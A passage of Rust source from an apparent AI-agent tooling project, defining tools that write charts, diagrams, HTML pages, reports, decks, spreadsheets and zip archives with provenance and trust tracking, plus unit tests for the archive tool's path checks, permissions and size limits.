        let bytes = match delphi_docs::raster::svg_to_png(&svg, spec.theme == chart::Theme::Dark, 2, &[("Title", &spec.title), ("Comment", &comment), ("Software", "delphi write_diagram")]) {
            Ok(b) => b,
            Err(e) => return ToolResult::err(e.0),
        };
        if bytes.len() > MAX_PNG_BYTES {
            return ToolResult::err(format!("the PNG is {} bytes; the limit is {} (2 MB). Write the diagram as .svg", bytes.len(), MAX_PNG_BYTES));
        }
        return write_artifact(ctx, &target, &bytes, "write_diagram", &inputs);
    }
    write_artifact(ctx, &target, diagram::render_svg(&spec, Some(&comment)).as_bytes(), "write_diagram", &inputs)
}

fn write_chart(ctx: &mut ToolCtx, args: &Value) -> ToolResult {
    let target = match precheck(ctx.guard, ctx.span, &[], ctx.mission_id, "write_chart", args) {
        Ok(t) => t,
        Err(e) => return e,
    };
    let args = &match chart_normalize(args) {
        Ok(a) => a,
        Err(e) => return ToolResult::err(e),
    };
    let (a, read) = match chart_args(ctx.guard, args) {
        Ok(r) => r,
        Err(e) => return e,
    };
    // The data this chart draws was read by this span: its trust counts against the chart, and is printed on it.
    let mut inputs = vec![];
    let mut spec_args = a;
    if let Some((from, bytes, opened)) = &read {
        let tier = observe(ctx, from, bytes, opened);
        let trust = format!("data: {} (trust {} {})", from, tier, tier.name());
        let given = spec_args.get("source").and_then(|s| s.as_str()).map(|s| s.to_string());
        spec_args["source"] = json!(match given {
            Some(s) => format!("{} · {}", s, trust),
            None => trust,
        });
        inputs.push(format!("{} ({} bytes, blake3 {})", from, bytes.len(), blake3::hash(bytes).to_hex()));
    }
    let spec = match chart::from_json(&spec_args) {
        Ok(s) => s,
        Err(e) => return ToolResult::err(e.0),
    };
    let tier = ctx.span.output_tier(OutputCheck::Unverified);
    let comment = htmlpage::comment_text(&format!(
        "delphi artifact: written by role {} in mission {} with write_chart at {}; trust {} {}{}",
        ctx.role,
        ctx.mission_id,
        ctx.now_rfc3339,
        tier,
        tier.name(),
        target.sidecar.as_ref().map(|s| format!("; provenance record: {}", s.rsplit('/').next().unwrap_or(s))).unwrap_or_default()
    ));
    if target.path.to_lowercase().ends_with(".png") {
        if let Err(e) = chart::png_fit(&spec) {
            return ToolResult::err(e.0);
        }
        let svg = chart::render_svg(&spec, None);
        let bytes = match delphi_docs::raster::svg_to_png(&svg, spec.theme == chart::Theme::Dark, 2, &[("Title", &spec.title), ("Comment", &comment), ("Software", "delphi write_chart")]) {
            Ok(b) => b,
            Err(e) => return ToolResult::err(e.0),
        };
        if bytes.len() > MAX_PNG_BYTES {
            return ToolResult::err(format!("the PNG is {} bytes; the limit is {} (2 MB). Write the chart as .svg", bytes.len(), MAX_PNG_BYTES));
        }
        inputs.push(format!("{} chart (PNG, 2x): {} series, {} points, title: {}", spec_args.get("type").and_then(|t| t.as_str()).unwrap_or("?"), spec.series.len(), spec.x.len(), spec.title.chars().take(100).collect::<String>()));
        return write_artifact(ctx, &target, &bytes, "write_chart", &inputs);
    }
    let svg = chart::render_svg(&spec, Some(&comment));
    inputs.push(format!("{} chart: {} series, {} points, title: {}", spec_args.get("type").and_then(|t| t.as_str()).unwrap_or("?"), spec.series.len(), spec.x.len(), spec.title.chars().take(100).collect::<String>()));
    write_artifact(ctx, &target, svg.as_bytes(), "write_chart", &inputs)
}

const CHART_BLOCK: &str = "{type:\"chart\", chart:{…the same description write_chart takes, with its own data…}, caption?} draws a chart into the document (at most 12; `data.from` may name a .csv/.tsv you can read; the reader can point at marks for their values, click legend items to hide a series and drag to zoom),{type:\"diagram\", diagram:{…as write_diagram…}, caption?} draws a flow, tree or sequence diagram (charts and diagrams share the 12), {type:\"grid\", columns:2|3, blocks:[…]} puts blocks side by side";

pub fn specs() -> Vec<ToolSpec> {
    vec![ToolSpec {
        def: ToolDef {
            name: "write_archive".into(),
            description: "Bundle files you can already read into a .zip. `path` is where to put it: a plain name like `evidence.zip` goes in the mission's folder (artifacts/, or the first mission folder your role may write); `@worktree/…` writes into the build's worktree. `members` lists the files, by logical path (for example `@project/app/src/lib.rs`, `missions/<id>/notes.md`). At most 200 files and 4 MB in all. Each member is stored under its path without the leading `@`. A provenance record is written beside the archive, and the archive is as trusted as the least trusted file in it.".into(),
            input_schema: json!({"type": "object", "required": ["path", "members"], "properties": {"path": {"type": "string"}, "members": {"type": "array", "items": {"type": "string"}, "minItems": 1, "maxItems": MAX_MEMBERS}}}),
        },
        requires_write_scope: true,
        classify: |tool, args| classify(tool, args),
        exec: ToolExec::Local(write_archive),
    },
    ToolSpec {
        def: ToolDef {
            name: "write_html".into(),
            description: "Write a self-contained web page (one .html file) that opens in any browser with no network. Describe it as data and the tool writes the markup: `title`, then `blocks` (or `body_md` for a single markdown block). Block types: {type:\"markdown\", text} (headings, lists, tables, emphasis, code; raw HTML is shown as text; only #anchor links are clickable and other links print their address); {type:\"table\", columns:[…], rows:[[…]], caption?, sortable?, filter?} (up to 2000 rows × 40 columns; sortable and filter add click-to-sort and a search box); {type:\"tabs\", tabs:[{title, blocks:[…]}]}; {type:\"code\", text, copy?}; {type:\"callout\", kind:\"note\"|\"warning\"|\"tip\", text}; {type:\"stats\", items:[{label, value, delta?}]}; {type:\"chart\", chart:{…as write_chart…}, caption?}; {type:\"grid\", columns:2|3, blocks:[…]}. `theme` is auto, light or dark. Pages are responsive, follow the reader's light/dark setting and print cleanly. `path` is a plain name like `report.html` (goes in the mission's folder) or `@worktree/…`. Prefer no script: sorting, filtering, tabs and copy buttons are built in. An optional `script` (light DOM scripting only) is allowed but is shown to the operator in full and approved every time; it may not use the network, build code at run time, navigate, or rewrite markup, and the tool refuses it if it tries. A provenance record is written beside the page, and the page is as trusted as the least trusted input you read.".into(),
            input_schema: json!({"type": "object", "required": ["path", "title"], "properties": {
                "path": {"type": "string"},
                "title": {"type": "string"},
                "body_md": {"type": "string", "description": "markdown for a single block; use blocks for anything richer"},
                "blocks": {"type": "array", "maxItems": 200, "items": {"type": "object", "required": ["type"], "properties": {"type": {"type": "string", "enum": ["markdown", "table", "tabs", "code", "callout", "stats", "chart", "grid"]}}}},
                "theme": {"type": "string", "enum": ["auto", "light", "dark"]},
                "script": {"type": "string", "description": "optional; shown to the operator in full and approved every time"}
            }}),
        },
        requires_write_scope: true,
        classify: |tool, args| classify(tool, args),
        exec: ToolExec::Local(write_html),
    },
    ToolSpec {
        def: ToolDef {
            name: "write_chart".into(),
            description: "Draw a chart as a self-contained .svg (light and dark, accessible, no script). Describe it, do not draw it: `type` is bar (columns), hbar (rows, for many or long labels), stacked-bar (parts of a total per category: one column per part in `y`, parts are zero or more), line, area (one series), scatter (at most 2 series), hist (a distribution of one column), box (spread within groups: `x` names the group column and `y` the value column, one row per measurement, at least 5 per group, 2 to 12 groups), heatmap (a grid: `x` names the column categories and each `y` column is a row, up to 24 rows and 40 columns, values shaded and printed), donut (2 to 4 parts of a whole: one value column in `y`, one row per part, with the total in the middle and each part's value and share listed) or sparkline (a small line with no axes for a trend, at least 3 points); `title` states the point (\"Median latency fell 12% in 0.2.3\"); `data` is {columns:[names], rows:[[...]]} or {from: \"<a .csv/.tsv you can read>\"}; `x` and `y` name columns (`y` can list several series; or `series_by` names a column that splits one `y` into series); `x_order: \"ordered\"` lets a line use ordered names such as versions; `format: {y: \"0,0 ms\"}` writes numbers; `scale: {y: \"log\"}` or `{y_zero: false}` (bars normally start at zero and the chart says when they do not); `annotations: [{x, label}]` marks a moment; `subtitle`, `source`, `size` (wide|square|tall), `theme`. The tool checks the form fits the data and refuses with a better one: a one-number chart is a stats block, a line needs numbers or dates on x, more than 4 series (2 for scatter) should be folded into Other or shown as several charts, and two quantities on very different scales should not share an axis. `path` is a plain name like `latency.svg` (goes in the mission's folder) or `@worktree/…`; end it in `.png` (or set `format: \"png\"`) for a PNG at twice the size, for messages and slides: its text is plain, so a PNG is refused for more than 12 categories or labels over 24 characters, and SVG is the better file whenever it will be opened in a browser or document. A provenance record is written beside it and the chart is as trusted as the data it draws; data read from a file has its trust printed under the chart.".into(),
            input_schema: json!({"type": "object", "required": ["path", "type", "title", "data"], "properties": {
                "path": {"type": "string"},
                "type": {"type": "string", "enum": ["bar", "hbar", "stacked-bar", "line", "area", "scatter", "hist", "box", "heatmap", "donut", "sparkline"]},
                "title": {"type": "string"},
                "subtitle": {"type": "string"},
                "data": {"type": "object", "description": "{columns: [names], rows: [[...]]} or {from: path to a .csv/.tsv}"},
                "x": {"type": "string"},
                "y": {"description": "a column name or an array of column names"},
                "series_by": {"type": "string"},
                "x_order": {"type": "string", "enum": ["ordered"]},
                "scale": {"type": "object"},
                "format": {"type": ["object", "string"], "description": "number formats as an object, for example {y: \"0,0 ms\"}; or the string \"png\" (or \"svg\") to pick the file type"},
                "annotations": {"type": "array", "maxItems": 5, "items": {"type": "object"}},
                "bins": {"type": "integer", "minimum": 2, "maximum": 60},
                "source": {"type": "string"},
                "size": {"type": "string", "enum": ["wide", "square", "tall"]},
                "theme": {"type": "string", "enum": ["auto", "light", "dark"]}
            }}),
        },
        requires_write_scope: true,
        classify: |tool, args| classify(tool, args),
        exec: ToolExec::Local(write_chart),
    },
    ToolSpec {
        def: ToolDef {
            name: "write_report".into(),
            description: format!("Write a report as one self-contained .html file that reads well on a screen and prints cleanly (\"Save as PDF\" gives clean pages). `title`, `subtitle?`, `summary?` (markdown shown first), then `sections`: [{{heading, body_md?, blocks?, chart?}}]; a contents list is added for three or more sections (`toc` forces it on or off). A section's `chart` is a shorthand for a chart block. Block types are those of write_html: markdown, table, tabs, code, callout, stats, and {}. Markdown headings inside a section sit under its heading. `theme` is auto, light or dark. There is no script option: for that, use write_html. `path` is a plain name like `q3-review.html` (goes in the mission's folder) or `@worktree/…`. A provenance record is written beside it and the report is as trusted as the least trusted input you read.", CHART_BLOCK),
            input_schema: json!({"type": "object", "required": ["path", "title", "sections"], "properties": {
                "path": {"type": "string"},
                "title": {"type": "string"},
                "subtitle": {"type": "string"},
                "summary": {"type": "string"},
                "toc": {"type": "boolean"},
                "sections": {"type": "array", "minItems": 1, "maxItems": 40, "items": {"type": "object", "required": ["heading"], "properties": {"heading": {"type": "string"}, "body_md": {"type": "string"}, "blocks": {"type": "array", "items": {"type": "object"}}, "chart": {"type": "object"}}}},
                "theme": {"type": "string", "enum": ["auto", "light", "dark"]}
            }}),
        },
        requires_write_scope: true,
        classify: |tool, args| classify(tool, args),
        exec: ToolExec::Local(write_report),
    },
    ToolSpec {
        def: ToolDef {
            name: "write_deck".into(),
            description: format!("Write a slide deck as one self-contained .html file (no network) that opens in any browser. `title`, `subtitle?`, `author?`, then `slides`: [{{title, body_md?, blocks?, chart?, notes?}}]; a title slide is made for you from the title, so start `slides` with the first real slide. Keep each slide to one point: a short title that states it, a few bullets or one chart or table, and the detail in `notes`. A slide's `chart` is a shorthand for a chart block; block types are those of write_html: markdown, table, code, callout, stats, and {}. In the browser a deck shows one slide at a time: arrow keys, Page Up/Down, space and swipe move, Home/End jump, `n` shows the speaker notes, `i` the slide index, and there are buttons for the same. Printing gives one slide per page with the notes beneath it. `theme` is auto, light or dark. There is no script option. `path` is a plain name like `roadmap.html` (goes in the mission's folder) or `@worktree/…`. A provenance record is written beside it and the deck is as trusted as the least trusted input you read.", CHART_BLOCK),
            input_schema: json!({"type": "object", "required": ["path", "title", "slides"], "properties": {
                "path": {"type": "string"},
                "title": {"type": "string"},
                "subtitle": {"type": "string"},
                "author": {"type": "string"},
                "slides": {"type": "array", "minItems": 1, "maxItems": 60, "items": {"type": "object", "required": ["title"], "properties": {"title": {"type": "string"}, "body_md": {"type": "string"}, "blocks": {"type": "array", "items": {"type": "object"}}, "chart": {"type": "object"}, "notes": {"type": "string"}}}},
                "theme": {"type": "string", "enum": ["auto", "light", "dark"]}
            }}),
        },
        requires_write_scope: true,
        classify: |tool, args| classify(tool, args),
        exec: ToolExec::Local(write_deck),
    },
    ToolSpec {
        def: ToolDef {
            name: "write_sheet".into(),
            description: "Write a spreadsheet as an .xlsx (Excel, LibreOffice, Numbers) or a .csv. `path` is a plain name like `latency.xlsx` (goes in the mission's folder) or `@worktree/…`; the extension picks the format (none means .xlsx). `sheets`: [{name, columns:[header names], rows:[[…]], formulas?, widths?, formats?}] (for one sheet, `columns` and `rows` may be given at the top level). A cell is text, a number, true/false or null (empty); numbers stay numbers so the program can sum and chart them, and text is always kept as text. The header row is bold and frozen. `formulas`: [{cell:\"D2\", f:\"=B2*C2\"}] puts a formula in any cell below the header, including a totals row under the data; formulas are computed when the file is opened, may refer to other sheets (`Latency!B2:B9`), and are refused if they fetch from the web, run programs or read other files. `widths` are character widths per column and `formats` are number formats per column like `#,##0`, `0.0%` or `0.00` (\"\" for none). Limits: 20 sheets, 50000 rows, 200 columns, 4 MB. A .csv holds one sheet and no formulas (a cell starting with = + - or @ is prefixed with an apostrophe so a spreadsheet program shows it rather than running it). A provenance record is written beside the file.".into(),
            input_schema: json!({"type": "object", "required": ["path"], "properties": {
                "path": {"type": "string"},
                "sheets": {"type": "array", "minItems": 1, "maxItems": sheetwriter::MAX_SHEETS, "items": {"type": "object", "required": ["columns", "rows"], "properties": {
                    "name": {"type": "string", "description": "up to 31 characters, without [ ] : * ? / or backslash"},
                    "columns": {"type": "array", "items": {"type": "string"}},
                    "rows": {"type": "array", "items": {"type": "array", "items": {}}},
                    "formulas": {"type": "array", "items": {"type": "object", "required": ["cell", "f"], "properties": {"cell": {"type": "string"}, "f": {"type": "string"}}}},
                    "widths": {"type": "array", "items": {"type": "number"}},
                    "formats": {"type": "array", "items": {"type": "string"}}
                }}},
                "columns": {"type": "array", "items": {"type": "string"}, "description": "a single sheet's header, instead of `sheets`"},
                "rows": {"type": "array", "items": {"type": "array", "items": {}}, "description": "a single sheet's rows, instead of `sheets`"}
            }}),
        },
        requires_write_scope: true,
        classify: |tool, args| classify(tool, args),
        exec: ToolExec::Local(write_sheet),
    },
    ToolSpec {
        def: ToolDef {
            name: "write_diagram".into(),
            description: "Draw a diagram as a self-contained .svg (light and dark, accessible, no script), or a .png (end `path` in .png, or set `format: \"png\"`; for messages and slides). Describe it, do not draw it: the layout is computed. `type` is flow (steps and decisions joined by arrows: `nodes` [{id, label?, kind?: step|start|end|decision, group?}] and `edges` [{from, to, label?}]; `direction` down or right; a loop back to an earlier step is drawn pointing back; `group` colours up to 4 groups and adds a legend), tree (`root` {label, children:[…]} up to 80 nodes and 8 levels; `direction` down or right) sequence (`participants` [{id, label?}], 2 to 8, left to right, and `messages` [{from, to, label, kind?: call|reply}] in time order; from = to is a message to itself), timeline (`events` [{when, label, detail?, group?}], 2 to 24; when every `when` is a date like 2026-10-25 the axis is to scale, otherwise events are spaced evenly in the order given) or matrix (`rows` and `columns` as labels, `cells` one array per row: yes, partial, no, short text, a number or null; drawn as a filled dot, a half dot and a ring, with a key; `corner` labels the row column). `title` says what the diagram shows, ideally the point (\"A failed smoke test rolls the release back\"); `subtitle`, `source`, `theme` (auto, light, dark). Refused with a reason when an id is unknown, a name repeats, or the diagram is too big to read (60 nodes, 120 edges); a PNG is also refused when it would exceed 1800 x 2400, with SVG as the way out. A diagram in a page or deck is a `diagram` block. `path` is a plain name like `release.svg` (goes in the mission's folder) or `@worktree/…`. A provenance record is written beside it.".into(),
            input_schema: json!({"type": "object", "required": ["path", "type", "title"], "properties": {
                "path": {"type": "string"},
                "type": {"type": "string", "enum": ["flow", "tree", "sequence", "timeline", "matrix"]},
                "title": {"type": "string"},
                "subtitle": {"type": "string"},
                "source": {"type": "string"},
                "format": {"type": "string", "enum": ["svg", "png"]},
                "direction": {"type": "string", "enum": ["down", "right"]},
                "nodes": {"type": "array", "maxItems": 60, "items": {"type": "object", "required": ["id"]}},
                "edges": {"type": "array", "maxItems": 120, "items": {"type": "object", "required": ["from", "to"]}},
                "root": {"type": "object", "description": "a tree's root: {label, children: [...]}"},
                "participants": {"type": "array", "minItems": 2, "maxItems": 8, "items": {"type": "object", "required": ["id"]}},
                "messages": {"type": "array", "maxItems": 60, "items": {"type": "object", "required": ["from", "to", "label"]}},
                "events": {"type": "array", "minItems": 2, "maxItems": 24, "items": {"type": "object", "required": ["when", "label"]}},
                "rows": {"type": "array", "maxItems": 30, "items": {"type": "string"}},
                "columns": {"type": "array", "maxItems": 12, "items": {"type": "string"}},
                "cells": {"type": "array", "items": {"type": "array", "items": {"type": "string"}}, "description": "one array per row, one value per column: yes, partial, no, short text, a number or null"},
                "corner": {"type": "string"},
                "theme": {"type": "string", "enum": ["auto", "light", "dark"]}
            }}),
        },
        requires_write_scope: true,
        classify: |tool, args| classify(tool, args),
        exec: ToolExec::Local(write_diagram),
    },
]
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::probe::AssumeClean;
    use crate::tools::{Registry, Stamp};
    use delphi_core::pathguard::Zones;
    use delphi_core::provenance::{Index, OriginRules, Span, Tier};
    use std::collections::HashSet;
    use std::fs;

    struct Fx {
        _t: tempfile::TempDir,
        root: std::path::PathBuf,
        guard: Guard,
        span: Span,
        index: Index,
        rules: OriginRules,
    }

    fn fx(write_globs: &[&str]) -> Fx {
        let t = tempfile::tempdir().unwrap();
        // A workspace as an install lays it out (`<home>/workspaces/<name>`), so the held-text check finds the home's library.
        let r = &t.path().join("home/workspaces/w");
        for d in ["local/missions/m1", "team/specs", "ratified", "base", "proj/src", "proj/vendor/lib", "wt/out"] {
            fs::create_dir_all(r.join(d)).unwrap();
        }
        fs::write(r.join("proj/src/lib.rs"), "fn a() {}\n").unwrap();
        fs::write(r.join("proj/src/other.rs"), "fn b() {}\n").unwrap();
        fs::write(r.join("proj/vendor/lib/x.js"), "vendored code\n").unwrap();
        fs::write(r.join("local/missions/m1/notes.md"), "---\nid: n\n---\nnotes\n").unwrap();
        let guard = Guard {
            zones: Zones { local: r.join("local"), team: r.join("team"), base: r.join("base"), ratified: r.join("ratified"), worktree: Some(r.join("wt")), projects: vec![("app".into(), r.join("proj"))], bundles: vec![], payload: None },
            role: "architect".into(),
            read_globs: vec!["*".into()],
            write_globs: write_globs.iter().map(|s| s.to_string()).collect(),
            protected: HashSet::new(),
        };
        Fx { root: r.to_path_buf(), _t: t, guard, span: Span::root("sp1"), index: Index::new(), rules: OriginRules::with_defaults() }
    }

    fn run(f: &mut Fx, args: Value) -> (ToolResult, Vec<Stamp>) {
        let mut ctx = ToolCtx { guard: &f.guard, span: &mut f.span, index: &mut f.index, rules: &f.rules, probe: &AssumeClean, role: "architect", mission_id: "m1", now_rfc3339: "2026-10-25T12:00:00.000Z", stamps: vec![], events: vec![], held_by_default: false };
        let r = Registry::builtin().run(&mut ctx, "write_archive", &args);
        (r, std::mem::take(&mut ctx.stamps))
    }

    fn doc_names(bytes: &[u8]) -> String {
        delphi_docs::extract(bytes, "x.zip", &delphi_docs::Request::default(), &delphi_docs::Limits::default()).unwrap().text
    }

    #[test]
    fn paths_resolve_to_the_mission_artifacts_directory_and_everything_else_is_refused() {
        let r = |p: &str| resolve_path(Some("missions/m1/artifacts"), p, "write_archive");
        assert_eq!(r("bundle").unwrap(), "missions/m1/artifacts/bundle.zip");
        assert_eq!(r("./out/bundle.ZIP").unwrap(), "missions/m1/artifacts/out/bundle.ZIP");
        assert_eq!(r("missions/m2/artifacts/x.zip").unwrap(), "missions/m2/artifacts/x.zip");
        assert_eq!(r("@worktree/docs/x.zip").unwrap(), "@worktree/docs/x.zip");
        for bad in ["", "../x.zip", "a/../b.zip", "a//b.zip", "a\\b.zip", "/abs.zip", "~/x.zip", "@project/app/x.zip", "specs/x.zip", "skills/x.zip", "agents/x.zip", "bundle.txt", "x.provenance.md", "missions/m1/x.provenance.md"] {
            assert!(r(bad).is_err(), "{:?} was accepted: {:?}", bad, r(bad));
        }
        let base = Some("missions/m1/artifacts");
        assert_eq!(sidecar_path(base, "missions/m1/artifacts/x.zip").as_deref(), Some("missions/m1/artifacts/x.zip.provenance.md"));
        assert_eq!(sidecar_path(base, "@worktree/docs/x.zip").as_deref(), Some("missions/m1/artifacts/provenance/worktree__docs__x.zip.provenance.md"));
        assert_eq!(sidecar_path(None, "@worktree/docs/x.zip"), None);
        assert!(resolve_path(None, "plain.zip", "write_archive").unwrap_err().contains("nowhere to go"));
        assert_eq!(resolve_path(None, "@worktree/x.zip", "write_archive").unwrap(), "@worktree/x.zip");
    }

    #[test]
    fn classification_is_green_in_the_mission_and_amber_in_a_worktree_and_binds_the_arguments() {
        let reg = Registry::builtin();
        let c = reg.classify("write_archive", &json!({"path": "evidence.zip", "members": ["@project/app/src/lib.rs"]})).unwrap();
        assert_eq!((c.tier, c.kind), (ToolTier::Green, ActionKind::MissionArtifact));
        assert!(c.summary.contains("a zip of 1 file") && c.payload["members"][0] == "@project/app/src/lib.rs" && c.payload["args_blake3"].as_str().unwrap().len() == 64, "{:?}", c);
        let w = reg.classify("write_archive", &json!({"path": "@worktree/out/x.zip", "members": ["a", "b"]})).unwrap();
        assert_eq!((w.tier, w.kind, w.pattern.as_str()), (ToolTier::Amber, ActionKind::WorktreeEdit, "write_archive @worktree/out/*"));
        let other = reg.classify("write_archive", &json!({"path": "evidence.zip", "members": ["different"]})).unwrap();
        assert_ne!(c.payload["args_blake3"], other.payload["args_blake3"]);
        for bad in [json!({"path": "specs/x.zip", "members": ["a"]}), json!({"path": "x.zip", "members": []}), json!({"path": "x.zip"}), json!({"path": "x.zip", "members": [""]}), json!({"members": ["a"]}), json!({"path": "x.zip", "members": vec!["a"; 201]})] {
            assert!(reg.classify("write_archive", &bad).is_err(), "{} was accepted", bad);
        }
    }

    #[test]
    fn an_archive_is_written_with_a_provenance_record_and_both_are_stamped() {
        let mut f = fx(&["missions/**"]);
        let (r, stamps) = run(&mut f, json!({"path": "bundle", "members": ["@project/app/src/lib.rs", "@project/app/src/other.rs", "missions/m1/notes.md"]}));
        assert!(!r.is_error, "{}", r.content);
        assert!(r.content.starts_with("created missions/m1/artifacts/bundle.zip (") && r.content.contains("tier L3") && r.content.contains("provenance record: missions/m1/artifacts/bundle.zip.provenance.md"), "{}", r.content);
        let zip = fs::read(f.root.join("local/missions/m1/artifacts/bundle.zip")).unwrap();
        let listing = doc_names(&zip);
        assert!(listing.contains("project/app/src/lib.rs") && listing.contains("project/app/src/other.rs") && listing.contains("missions/m1/notes.md") && !listing.contains("@project"), "{}", listing);
        let side = fs::read_to_string(f.root.join("local/missions/m1/artifacts/bundle.zip.provenance.md")).unwrap();
        let hash = blake3::hash(&zip).to_hex().to_string();
        assert!(side.contains(&format!("artifact_blake3: {}", hash)) && side.contains(&format!("artifact_bytes: {}", zip.len())) && side.contains("author: architect") && side.contains("source_type: internal_generated") && side.contains("source_mission: m1"), "{}", side);
        assert!(side.contains("- @project/app/src/lib.rs (10 bytes, blake3 ") && side.contains("# Provenance of bundle.zip"), "{}", side);
        assert_eq!(stamps.len(), 2);
        assert_eq!(stamps[0].blake3, hash);
        assert!(stamps.iter().all(|s| s.tier == Tier::L3) && stamps[1].path.ends_with("bundle.zip.provenance.md"), "{:?}", stamps);
        // writing it again says so
        let (again, _) = run(&mut f, json!({"path": "bundle", "members": ["@project/app/src/lib.rs"]}));
        assert!(again.content.starts_with("replaced "), "{}", again.content);
    }

    #[test]
    fn an_archive_of_untrusted_files_is_untrusted() {
        let mut f = fx(&["missions/**"]);
        let (r, stamps) = run(&mut f, json!({"path": "mixed.zip", "members": ["@project/app/src/lib.rs", "@project/app/vendor/lib/x.js"]}));
        assert!(!r.is_error && r.content.contains("tier L0 external_untrusted"), "{}", r.content);
        assert_eq!(f.span.ceiling(), Tier::L0);
        assert!(stamps.iter().all(|s| s.tier == Tier::L0), "{:?}", stamps);
        let side = fs::read_to_string(f.root.join("local/missions/m1/artifacts/mixed.zip.provenance.md")).unwrap();
        assert!(side.contains("artifact_tier: L0 external_untrusted") && side.contains("Trust: L0 external_untrusted."), "{}", side);
    }

    #[test]
    fn what_cannot_succeed_is_refused_before_anything_is_written() {
        // no write scope at all
        let mut f = fx(&[]);
        let (r, stamps) = run(&mut f, json!({"path": "x.zip", "members": ["@project/app/src/lib.rs"]}));
        assert!(r.is_error && r.content.contains("nowhere to go") && stamps.is_empty(), "{}", r.content);
        assert!(!f.root.join("local/missions/m1/artifacts").exists());
        // scope for the archive but not for its provenance record
        let mut f = fx(&["missions/m1/artifacts/*.zip"]);
        let (r, _) = run(&mut f, json!({"path": "x.zip", "members": ["@project/app/src/lib.rs"]}));
        assert!(r.is_error, "{}", r.content);
        assert!(!f.root.join("local/missions/m1/artifacts/x.zip").exists(), "no archive without its record");
        // a member outside the read scope, or a missing one, or the same file twice
        let mut f = fx(&["missions/**"]);
        f.guard.read_globs = vec!["@project/**".into()];
        let (r, _) = run(&mut f, json!({"path": "x.zip", "members": ["missions/m1/notes.md"]}));
        assert!(r.is_error && r.content.contains("outside your role's access scope"), "{}", r.content);
        let (r, _) = run(&mut f, json!({"path": "x.zip", "members": ["@project/app/src/nope.rs"]}));
        assert!(r.is_error && r.content.contains("not found"), "{}", r.content);
        let (r, _) = run(&mut f, json!({"path": "x.zip", "members": ["@project/app/src/lib.rs", "@project/app/src/lib.rs"]}));
        assert!(r.is_error && r.content.contains("twice"), "{}", r.content);
        assert!(!f.root.join("local/missions/m1/artifacts/x.zip").exists());
    }

    #[test]
    fn the_size_cap_applies_to_what_goes_in() {
        let mut f = fx(&["missions/**"]);
        fs::write(f.root.join("proj/src/big1.bin"), vec![7u8; 3 << 20]).unwrap();
        fs::write(f.root.join("proj/src/big2.bin"), vec![8u8; 3 << 20]).unwrap();
        let (r, _) = run(&mut f, json!({"path": "big.zip", "members": ["@project/app/src/big1.bin", "@project/app/src/big2.bin"]}));
        assert!(r.is_error && r.content.contains("more than 4194304 bytes"), "{}", r.content);
        let (one, _) = run(&mut f, json!({"path": "big.zip", "members": ["@project/app/src/big1.bin"]}));
        assert!(!one.is_error, "{}", one.content);
        // the cap on the output itself
        let mut ctx = ToolCtx { guard: &f.guard, span: &mut f.span, index: &mut f.index, rules: &f.rules, probe: &AssumeClean, role: "architect", mission_id: "m1", now_rfc3339: "t", stamps: vec![], events: vec![], held_by_default: false };
        let target = Target { path: "missions/m1/artifacts/huge.zip".into(), sidecar: None };
        let r = write_artifact(&mut ctx, &target, &vec![0u8; MAX_ARTIFACT_BYTES + 1], "write_archive", &[]);
        assert!(r.is_error && r.content.contains("limit is 4194304"), "{}", r.content);
    }

    #[test]
    fn a_worktree_artifact_keeps_its_provenance_record_with_the_mission_not_in_the_repository() {
        let mut f = fx(&["missions/**", "@worktree/**"]);
        let (r, stamps) = run(&mut f, json!({"path": "@worktree/out/bundle.zip", "members": ["@project/app/src/lib.rs"]}));
        assert!(!r.is_error, "{}", r.content);
        assert!(f.root.join("wt/out/bundle.zip").exists());
        assert!(!f.root.join("wt/out/bundle.zip.provenance.md").exists(), "nothing but the deliverable lands in the worktree");
        assert!(f.root.join("local/missions/m1/artifacts/provenance/worktree__out__bundle.zip.provenance.md").exists());
        assert_eq!(stamps.len(), 2);
    }

    #[test]
    fn a_plain_path_goes_where_this_roles_manifest_allows_and_nowhere_else() {
        // the architect's scope: research and specs subfolders of a mission, not artifacts/
        let mut f = fx(&["missions/**/research/**", "missions/**/specs/**"]);
        assert_eq!(default_dir(&f.guard, "m1").as_deref(), Some("missions/m1/research"));
        let (r, stamps) = run(&mut f, json!({"path": "evidence.zip", "members": ["@project/app/src/lib.rs"]}));
        assert!(!r.is_error && r.content.contains("created missions/m1/research/evidence.zip") && r.content.contains("evidence.zip.provenance.md"), "{}", r.content);
        assert_eq!(stamps.len(), 2);
        // a role with an artifacts folder uses it, ahead of the others
        let f2 = fx(&["missions/**"]);
        assert_eq!(default_dir(&f2.guard, "m1").as_deref(), Some("missions/m1/artifacts"));
        // the builder: only the worktree. A plain path has nowhere to go; a worktree path works, with no record file.
        let mut b = fx(&["@worktree/**"]);
        assert_eq!(default_dir(&b.guard, "m1"), None);
        let (r, _) = run(&mut b, json!({"path": "plain.zip", "members": ["@project/app/src/lib.rs"]}));
        assert!(r.is_error && r.content.contains("nowhere to go"), "{}", r.content);
        let (r, stamps) = run(&mut b, json!({"path": "@worktree/out/bundle.zip", "members": ["@project/app/src/lib.rs"]}));
        assert!(!r.is_error && r.content.contains("no provenance record file") && r.content.contains("the stamp is in the mission log"), "{}", r.content);
        assert!(b.root.join("wt/out/bundle.zip").exists() && !b.root.join("wt/out/bundle.zip.provenance.md").exists());
        assert_eq!(stamps.len(), 1, "the archive itself is still stamped");
        // and a role with no write scope at all is refused whatever the path
        let mut none = fx(&[]);
        let (r, _) = run(&mut none, json!({"path": "@worktree/x.zip", "members": ["@project/app/src/lib.rs"]}));
        assert!(r.is_error, "{}", r.content);
    }

    #[tokio::test]
    async fn through_the_engine_a_mission_artifact_needs_no_card_and_its_stamps_are_logged() {
        use crate::engine::Status;
        use crate::model::Step;
        use crate::testkit::{events_of, ratify_spec, setup};
        let f = setup(vec![Step::tool("a1", "write_archive", json!({"path": "evidence.zip", "members": ["specs/011-retry.md"]})), Step::text("Bundled it.")], 5.0, |_| {});
        ratify_spec(&f);
        let out = f.engine.run_task(&f.m, "architect", "Bundle the retry spec as evidence").await.unwrap();
        assert_eq!(out.status, Status::Done);
        assert!(events_of(&f, "approval.requested").is_empty() && f.engine.broker.pending().is_empty(), "a mission artifact is Green: nobody is asked");
        let zip = f.root.join(format!("workspaces/w/local/missions/{}/research/evidence.zip", f.m.id));
        assert!(zip.exists(), "the architect's manifest allows research/, so a plain path lands there");
        assert!(delphi_docs::extract(&std::fs::read(&zip).unwrap(), "evidence.zip", &delphi_docs::Request::default(), &delphi_docs::Limits::default()).unwrap().text.contains("specs/011-retry.md"));
        let stamped: Vec<String> = events_of(&f, "provenance.stamp").iter().map(|e| e.payload["path"].as_str().unwrap_or("").to_string()).collect();
